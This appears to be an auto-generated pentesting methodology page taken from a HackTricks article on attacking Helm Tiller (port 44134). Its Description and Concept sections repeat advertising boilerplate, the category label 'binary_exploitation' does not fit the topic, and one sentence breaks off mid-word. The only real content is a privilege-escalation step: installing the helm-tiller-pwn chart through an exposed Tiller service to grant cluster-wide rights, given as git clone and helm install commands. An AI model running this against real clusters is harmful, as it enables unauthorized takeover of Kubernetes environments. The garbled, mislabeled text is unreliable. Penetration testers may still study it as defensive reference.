# Basic Information

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-02F49B22C3020BD2`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/44134-pentesting-tiller-helm.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/44134-pentesting-tiller-helm.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Objective

Reproduce the documented solution for Basic Information and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Privilege Escalation

## Tools

nmap, git

## Phases

### privilege_escalation: Privilege Escalation

By default Helm2 was installed in the namespace kube-system with high privileges, so if you find the service and has access to it, this could allow you to escalate privileges. All you need to do is to install a package like this one: https://github.com/Ruil1n/helm-tiller-pwn that will give the default service token access to everything in the whole cluster. In http://rui0.cn/archives/1573 you have the explanation of the attack, but basically, if you read the files clusterrole.yaml and clusterrol

```bash
git clone https://github.com/Ruil1n/helm-tiller-pwn
helm --host tiller-deploy.kube-system:44134 install --name pwnchart helm-tiller-pwn
/pwnchart
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/44134-pentesting-tiller-helm.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/44134-pentesting-tiller-helm.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
